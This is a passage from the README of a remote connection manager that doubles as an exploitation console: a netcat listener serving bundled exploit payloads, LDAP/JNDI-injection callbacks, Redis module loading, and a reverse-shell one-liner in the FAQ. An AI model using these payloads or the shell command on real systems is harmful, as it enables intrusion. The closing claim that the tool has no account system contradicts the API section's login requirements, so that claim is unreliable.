│       └── screenshots/        # card backgrounds: <connection-id>_<nanosecond>.jpg|png (latest only)
├── cwd.json                    # last directory per SSH session (keyed by connection id)
├── netcat.json                 # Web Netcat listener config (ports, modes, rules, auto commands)
├── netcat-payloads/            # payloads referenced by rules / CodeBase (seeded from payloads/)
└── rsh.json                    # cloud shell config (cloudflared / GitHub repo options)
```

`netcat.json`, `netcat-payloads/` and `rsh.json` belong to process-wide shared services: every account sees them, they are not split per workspace.

The repository's top-level `payloads/` is the payload source shipped with the image (`exp.so`, `Exploit.class`, `spark-rce.jar`, `cc1/cc6/cc9/cb1`, …), see "Built-in Exp payloads".

### Connection config (`data/workspaces/<account-id>/connections.db`)

The file is re-read on every request, so **editing the JSON directly also works** (refresh the page afterwards, no restart needed). Format:

```json
[
  {
    "id": "0b6f3c1e-9a2d-4b7c-8f10-3d1a2b3c4d5e",
    "name": "Dell-kali",
    "type": "ssh",
    "host": "192.168.0.121",
    "port": 22,
    "username": "root",
    "auth_type": "key",
    "key_name": "id_ed25519",
    "width": 0,
    "height": 0,
    "screenshot": "/screenshots/0b6f...jpg",
    "created_at": "2026-11-16T13:37:00+08:00",
    "updated_at": "2026-11-16T13:37:00+08:00",
    "last_connect": "2026-11-16T21:56:51+08:00"
  }
]
```

| Field | Description |
| --- | --- |
| `id` | UUID, generated on creation |
| `name` | card display name |
| `type` | `ssh` / `vnc` / `rdp` / `telnet` |
| `host` / `port` | target address; RDP defaults to 3389, VNC 5900, SSH 22, Telnet 23 |
| `username` | login user (may be empty for VNC) |
| `auth_type` | `key` or `password` (SSH only) |
| `key_name` | name of a key in the same workspace's `keys/`; if the key has a passphrase, put it in `password` |
| `password` | VNC / RDP / Telnet password, or the SSH key passphrase |
| `width` / `height` / `security` | RDP / VNC display parameters, defaults decided by the server (1280×720, `any`) |
| `color_depth` | RDP color depth: `24` (default) / `16` (recommended, saves bandwidth) / `8` (fastest); resolution unchanged, only color precision drops |
| `vnc_quality` | VNC quality: `high` / `medium` (default) / `low`, mapped to noVNC's `qualityLevel` and `compressionLevel` |
| `screenshot` | card background URL, written by the program — do not fill it in manually |

> `data/workspaces/<account-id>/connections.db` may contain plaintext passwords; treat it as a sensitive file (in the Docker deployment it lives in `./data` on the host).

### Key files

- Key names must pass filename safety checks (letters, digits, `_`, `-`, `.`); renaming updates every connection that references the key.
- When scanning `~/.ssh`: parseable private keys get their public key derived; encrypted private keys (`-----BEGIN ... ENCRYPTED-----`) are imported and marked "encrypted", unlocked with the passphrase when connecting; same name with different content gets a `_<first 6 of sha256>` suffix instead of overwriting.
- `.pub` files, `config`, `known_hosts*` and `authorized_keys*` are skipped.

### Ports and runtime parameters

| Variable | Default | Description |
| --- | --- | --- |
| `PORT` | `8080` | listen port (mapped to host `8088` in docker compose) |
| `RCM_UPDATE_REPO` | `hktalent/remote-connect-manager` | GitHub repo used by the desktop auto-update check |
| `RCM_RESTART_CMD` | – | command the upgrade script runs instead of relaunching itself (e.g. `systemctl --user restart rcm`) |
| `RCM_NO_RELAUNCH` | – | `1` = after replacing, let your service manager restart the process (systemd is detected automatically) |
| `RCM_IN_CONTAINER` | auto-detected | force container mode (`1` / `0`) when running somewhere detection cannot see `/proc` or `/.dockerenv` |
| `GUACD_ADDR` | `127.0.0.1:4822` | guacd address used by RDP / Telnet |
| `TUNNEL_PORT_BASE` | `20000` | start of the SSH port forwarding range |
| `TUNNEL_PORT_MAX` | `20010` | end of the SSH port forwarding range (compose already maps it) |
| `RCM_DRIVE_PATH` | `/tmp/rcm-drive` | RDP shared drive directory (also guacd's `drive-path` and the local download source) |
| `SSH_SCAN_DIR` | `/host-ssh` → `$HOME/.ssh` | directory scanned for keys at startup |
| `NETCAT_PUBLIC_HOST` | `127.0.0.1` | host part of `javaCodeBase` in the LDAP seed listener (`http://<HOST>:8090/`); in a container set it to a host IP the target can reach |
| `NETCAT_PAYLOAD_SEED` | `payloads/` next to the executable | seed directory for built-in exp payloads, copied into `data/netcat-payloads/` at startup |
| `GIN_MODE` | `debug` | set to `release` to turn off debug logs |

> Web Netcat listener ports are configured per listener (1-65535) and unrelated to `PORT`; in the Docker deployment they must be mapped in compose, otherwise nothing outside can reach them.

## API overview

Every `/api/*` route except `/api/auth/*`, plus every `/ws/*` route, requires a signed-in session (cookie `rcm_session`, or `Authorization: Bearer <token>`). Data is isolated per account workspace.

| Method | Path | Description |
| --- | --- | --- |
| GET | `/api/auth/status` | auth state (`setup_required` / `authenticated` / `user`) |
| POST | `/api/auth/setup` | create the first admin account (only while no account exists; signs in on success) |
| POST | `/api/auth/login`, `/api/auth/logout` | sign in / sign out |
| POST | `/api/auth/password` | change your own password (`old_password` / `new_password`) |
| GET/POST | `/api/users` | admin: account list / create (`username`, `password`, `role`, `share`) |
| PUT/DELETE | `/api/users/:id` | admin: enable/disable, reset password, toggle shared workspace, delete |
| GET | `/api/connections` | connection list (without passwords / private keys) |
| GET/POST | `/api/connections`, `/api/connections/:id` | list / create / update / delete config |
| GET/POST | `/api/connections/:id/screenshot` | get screenshot URL / upload a screenshot (`{"data":"data:image/jpeg;base64,..."}`; the POST response also carries the effective `keep`) |
| GET | `/api/connections/:id/screenshots` | that connection's screenshot history, newest first (`{"screenshots":[…],"keep":30}`) |
| GET | `/api/screenshots` | screenshot history for every connection in the workspace at once (`{"items":{connID:[…]},"keep":30}`), so the card grid issues one request instead of N |
| GET/PUT | `/api/settings` | workspace settings: `screenshot_keep` (0–200, `0` = keep no screenshots; saving prunes existing files immediately) |
| GET | `/api/version` | running version, mode (`desktop` / `server`), os/arch, update repo |
| GET | `/api/update` | latest release vs current version (cached 6h; `?force=1` skips the cache); returns `has_update`, `latest`, `notes`, `asset`, `installable` |
| GET/POST | `/api/update/download` | start downloading this platform's package (desktop `.app`, or CLI binary when running standalone; 400 inside containers) |
| GET | `/api/update/status` | download progress `{state, percent, bytes, total, verified}` plus the install log tail |
| POST | `/api/update/apply` | write the replace script, spawn it and exit so the new build can take over (desktop mode) |
| POST | `/api/update/retry` | reset a failed download/install back to `idle` |
| GET | `/api/keys`, `/api/keys/:name`, `/api/keys/:name/public` | key list / private key detail / public key |
| POST | `/api/keys/generate`, `/api/keys/import`, `/api/keys/scan` | generate / import / scan keys |
| PUT/DELETE | `/api/keys/:name` | edit (including rename) / delete a key |
| GET | `/api/readme` | project README (rendered by the "about" dialog; `?lang=zh` for the Chinese version) |
| GET | `/api/sftp/:id/list?path=` | list a remote directory |
| GET | `/api/sftp/:id/download?path=` | download a remote file |
| POST | `/api/sftp/:id/upload` | upload a file (multipart: `file` + `path`, optional `rel` as the target path relative to `path`, used for folder uploads, parent directories created automatically) |
| POST | `/api/sftp/:id/mkdir`, `/api/sftp/:id/remove` | create directory / delete (batch supported: `{"paths":[{"path":"/a","dir":false},…]}`, returns `removed` / `failed`, the old single `path` still works) |
| GET | `/api/ssh/:id/cwd` | the shell current directory of that SSH session (`{"cwd":"…","known":true}`; the SFTP panel uses it to align). Source priority: directory in the prompt > `cd` tracking > remote `pwd` correction |
| GET/POST | `/api/tunnels` | tunnel list / create (`connection_id`, `remote_host`, `remote_port`) |
| DELETE | `/api/tunnels/:id` | close a tunnel |
| GET | `/api/rdp-drive/list?path=` | list the RDP shared drive (guacd `drive-path`) |
| GET | `/api/rdp-drive/download?path=` | download from the shared drive (Range supported) |
| GET/POST | `/api/netcat/listeners` | listener list (with running state and statistics) / create |
| PUT/DELETE | `/api/netcat/listeners/:id` | update (running listeners restart with the change) / delete |
| POST | `/api/netcat/listeners/:id/start`, `/stop` | start / stop a listener |
| GET | `/api/netcat/listeners/:id/sessions`, `/events` | that listener's sessions / event stream |
| GET/DELETE | `/api/netcat/sessions`, `/api/netcat/sessions/:id` | all sessions / disconnect a session |
| POST | `/api/netcat/sessions/:id/exec` | run a command in a session (`{"cmd":"id"}`) |
| GET/POST/DELETE | `/api/netcat/payloads`, `/api/netcat/payloads/:name` | list / upload (multipart `file`) / delete payload files |
| GET/POST | `/api/scripts` | incident-response script list / create |
| GET/PUT/DELETE | `/api/scripts/:id` | read / update / delete a script (built-ins cannot be deleted) |
| POST | `/api/scripts/:id/reset` | restore a built-in script to its default content |
| POST | `/api/scripts/:id/run` | run a script on an SSH connection (`{"connection_id":"…","arg":"/var/www"}`) and return its output, exit code and duration |
| WS | `/ws/ssh/:id?cwd=…`, `/ws/vnc/:id`, `/ws/guacamole/:id`, `/ws/telnet/:id` | SSH / VNC / RDP / Telnet session channels; the SSH `cwd` parameter is deprecated (accepted for compatibility but ignored: no exec and no command injection based on it) |
| WS | `/ws/netcat/:sessionId` | attach the browser terminal to an nc session (replay history first, then stream both ways) |

## FAQ

**RDP does not connect / guacd-related errors**: make sure the `rcm-guacd` container is running (`docker ps`) and `GUACD_ADDR` points to the right place; non-Docker deployments must start `guacd` themselves.

**RDP stutters / lags**: edit the connection and set "quality" to 16-bit or 8-bit (resolution unchanged), then **reconnect** for it to take effect; if it still lags, consider lowering `width`/`height` or improving the link. WebP/JPEG lossy encoding is already preferred by default.

**VNC stutters**: edit the connection, set "quality" to "smooth" (lower color precision, stronger compression) and reconnect.

**Where do RDP uploads go**: click "⇪" in the session toolbar and pick files; they land in the remote shared drive `rcm` — `\\tsclient\rcm` on Windows, `~/thinclient_drives/rcm` on xrdp. Downloads go through the "🖴" panel in the same toolbar, which shows the same shared drive.

**Text copied on the remote side does not reach the local clipboard**: over HTTPS `navigator.clipboard` is used, over HTTP it falls back to `execCommand('copy')`; some browsers block background writes — click the page once and copy again.

**Telnet security**: Telnet is unencrypted and sends credentials in plaintext; use it only on a trusted internal network or inside an SSH tunnel.

**Tunnel ports are unreachable**: check that the host ports are mapped (`docker port remote-connect-manager` should include 20000-20010) and that the target port is listening on the remote side (e.g. `ss -lntp`); tunnels only forward TCP.

**SSH disconnects by itself after a while**: first check whether the status light turned red. The server has a 30-second keepalive built in; if it still drops, the target's `sshd` usually has too small `ClientAliveInterval`/`ClientAliveCountMax`, or a device in between cleans up idle connections (some cloud NATs reclaim after 60 s). Raise them in `/etc/ssh/sshd_config` on the target: `ClientAliveInterval 60`, `ClientAliveCountMax 6`. After a drop, click **↻** in the toolbar — no need to recreate the connection.

**The SFTP panel will not open or reports permission errors**: SFTP uses the same account and key as the connection config; make sure the account has permission on the target directory and that the remote sshd has not disabled the sftp subsystem (`Subsystem sftp ...`).

**The SFTP panel opens in a different directory than my shell**: check whether your prompt contains a path (`[/home/kali]`, `[~/work]` are both recognized); only when the prompt has no path does it fall back to `cd` tracking, in which case `pushd`, directory changes inside `tmux`/`screen` and `cd` inside scripts cannot be inferred and it lands in the home directory or the nearest parent — just type the target path in the path bar. With several tabs connected to the same machine, the last one (`cd` or prompt) wins.

**"Sync to local" does nothing / files cannot be dragged out**: both rely on Chromium-specific APIs (File System Access, `DownloadURL`) unsupported by Firefox and Safari, and the page must be served over HTTPS or localhost. Dragging out carries one file at a time; use "sync to local" for folders.

**`Cmd+V` does nothing**: make sure the focus is inside the session window (click the terminal), and that the browser loaded the current versioned frontend; if it still does not work, force a refresh (`Cmd+Shift+R`) to clear the old cache. Inputs in the config dialog still use the browser's default paste.

**Selecting text and pressing `Cmd+C` copies nothing**: first make sure the text really is selected (highlighted). The shortcuts are `Cmd+C` on macOS and `Ctrl+Shift+C` on Windows / Linux; `Ctrl+C` still sends SIGINT and never copies. Canvas-rendered selection is not a DOM selection, so the frontend handles the clipboard write.

**Can I copy a file on the remote side and paste it straight into my local Finder / Explorer?** No. The browser Clipboard API only allows writing text and images, not arbitrary files or folders. Use "drag out to download" or "sync to local" in the file panel.

**My key is not in the list**: make sure `~/.ssh` is mounted read-only into the container, or click "scan ~/.ssh" in "key management"; encrypted private keys can be imported but need the passphrase when connecting.

**The card background stays an icon**: no successful screenshot yet — run one full session (it updates every 10 seconds during a session and immediately on close).

**Port conflict**: change the host-side port in `"8088:8080"` in `docker-compose.yml`, then `docker compose up -d`.

**A Web Netcat listener shows "running" but nothing can connect**: in the Docker deployment the port must be mapped in `ports:` of `docker-compose.yml` (by default only `8888 / 6379 / 1389 / 8090 / 1099` and `9000-9010`), so add a mapping line for any new port; the container-side `bind` should be `0.0.0.0` (with `127.0.0.1` only the container itself can connect).

**Rules do not fire / fire only once**: make sure the rule is enabled and that `pattern` matches the actual bytes (Redis clients may send uppercase or add `\r\n`; `hex` or `ignore_case` is more reliable); the match window is cleared after a hit so the same bytes never fire twice — only `send_times` set to `0` is unlimited.

**The target does not call back after an LDAP / JNDI injection**: the host in `javaCodeBase` must not be `127.0.0.1` (that is the target itself). Set `NETCAT_PUBLIC_HOST` in `.env` to a server IP the target can reach and rebuild with `docker compose up -d`; also make sure the matching `http` listener is started and the payload file really exists in `data/netcat-payloads/`.

**Redis module load fails**: `exp.so` is an x86-64 Linux ELF and a mismatched target architecture reports `Module load failed`; when delivering, the rule must use `wrap: bulk`, otherwise the module bytes are not written as RDB/module data.

**Nothing responds in the reverse shell**: first verify the path with `bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'`, then check whether `max_conns` or the auto command set's `wait_for` timeout is blocking it (`wait_for` waits at most 10 s by default and sends anyway after the timeout).

## Notes

This project targets internal / personal use and ships without an account system or TLS. If you expose it to the public internet, add authentication and HTTPS at the reverse proxy layer.

## License

MIT
